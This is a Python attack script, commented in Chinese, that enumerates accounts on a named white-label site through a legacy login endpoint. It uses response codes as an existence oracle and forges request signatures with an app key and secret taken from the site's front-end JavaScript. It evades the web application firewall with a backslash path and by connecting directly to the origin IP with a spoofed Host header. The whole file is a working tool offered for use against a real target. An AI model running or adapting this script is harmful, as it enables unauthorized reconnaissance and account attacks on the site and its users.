#!/usr/bin/env python3
# KK 签名网关白标站：遗留登录端点 lg/ve4/login 用户名枚举（账号存在性预言机）
# 判据：code==22064 -> 存在；code==0 且 data.token 以 HY_ 开头 -> 不存在
# 依赖：requests
# 用法：
#   python3 lg_ve4_username_enum.py -n admin -n nouserzzq999            # 先跑对照
#   python3 lg_ve4_username_enum.py -f names.txt --ip <源站IP>          # 批量（直连源站）
#   python3 lg_ve4_username_enum.py -f names.txt                        # 走域名/前置
import argparse, hashlib, json, random, string, time
import requests
requests.packages.urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

DEFAULTS = {
    "host": "www.anbo1760.com",
    "path": "/api\\site\\group\\account\\lg\\ve4\\login",  # 反斜杠绕过 WAF，勿改成正斜杠
    "appkey": "K8W4FgBG36",       # 从前端 chunk JS 还原
    "secret": "<REDACTED>",       # 从前端 chunk JS 还原，换站必须重抓
    "site_id": "4",
}

def rand(n=16):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))

def build_sign(body_raw, nonce, ts, secret):
    # sha1(body_raw | nonce | ts | secret)
    return hashlib.sha1(f"{body_raw}|{nonce}|{ts}|{secret}".encode()).hexdigest()

def probe(sess, url, name, password, cfg):
    body_raw = json.dumps({"name": name, "password": password}, separators=(",", ":"))
    nonce, ts = rand(16), str(int(time.time()))
    headers = {
        "User-Agent": UA,
        "Content-Type": "application/json",
        "TB-CLIENT-TYPE": "web_s1",
        "TB-CLIENT-ORIGTYPE": "web",
        "TB-VERSION": "v1.0.1",
        "TB-SITE-ID": cfg["site_id"],
        "TB-UUID": "u-" + rand(12),
        "X-KK-APPKEY": cfg["appkey"],
        "X-KK-NONCE": nonce,
        "X-KK-TIMESTAMP": ts,
        "X-KK-SIGN": build_sign(body_raw, nonce, ts, cfg["secret"]),
    }
    r = sess.post(url, data=body_raw.encode(), headers=headers, timeout=15, verify=False)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"raw": r.text[:300]}

def classify(j):
    code = j.get("code")
    if code == 22064:
        return "EXIST"
    if code == 0:
        token = ((j.get("data") or {}).get("token") or "")
        return "NOT_EXIST" if token.startswith("HY_") else "CODE0_OTHER"
    return f"OTHER({code})"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-f", "--file", help="候选用户名文件，一行一个")
    ap.add_argument("-n", "--name", action="append", help="直接指定用户名（可多次）")
    ap.add_argument("--host", default=DEFAULTS["host"])
    ap.add_argument("--ip", help="源站 IP：直连并强制保留反斜杠路径（绕过前置 WAF）")
    ap.add_argument("--password", default="AnyNonEmpty1!", help="任意非空密码即可")
    ap.add_argument("--appkey", default=DEFAULTS["appkey"])
    ap.add_argument("--secret", default=DEFAULTS["secret"])
    ap.add_argument("--site-id", default=DEFAULTS["site_id"])
    ap.add_argument("--delay", type=float, default=0.2)
    args = ap.parse_args()

    names = list(args.name or [])
    if args.file:
        names += [l.strip() for l in open(args.file) if l.strip() and not l.startswith("#")]
    if not names:
        names = ["admin", "nouserzzq999", "rnd" + rand(8)]   # 默认先跑对照

    url = f"https://{args.host}" + DEFAULTS["path"]
    sess = requests.Session()
    if args.ip:
        # requests 的 url 解析会把反斜杠规范化成正斜杠，这里在 adapter 里重建最终 URL
        from requests.adapters import HTTPAdapter
        class Resolve(HTTPAdapter):
            def __init__(self, ip, host, path):
                self.ip, self.host, self.path = ip, host, path
                super().__init__()
            def send(self, request, **kw):
                request.url = f"https://{self.ip}{self.path}"
                request.headers["Host"] = self.host
                return super().send(request, **kw)
        sess.mount("https://", Resolve(args.ip, args.host, DEFAULTS["path"]))

    cfg = {"secret": args.secret, "appkey": args.appkey, "site_id": args.site_id}
    exist, t0 = [], time.time()
    for name in names:
        try:
            st, j = probe(sess, url, name, args.password, cfg)
            verdict = classify(j)
        except Exception as e:
            st, j, verdict = "-", {"err": str(e)}, "ERR"
        if verdict == "EXIST":
            exist.append(name)
        print(f"[{verdict:>10}] {name}  http={st}  {json.dumps(j, ensure_ascii=False)[:180]}")
        time.sleep(args.delay)
    dt = time.time() - t0
    print(f"\n== 存在 {len(exist)}/{len(names)}，耗时 {dt:.1f}s（{dt/max(len(names),1):.2f}s/名） ==")
    for n in exist:
        print("EXIST\t" + n)

if __name__ == "__main__":
    main()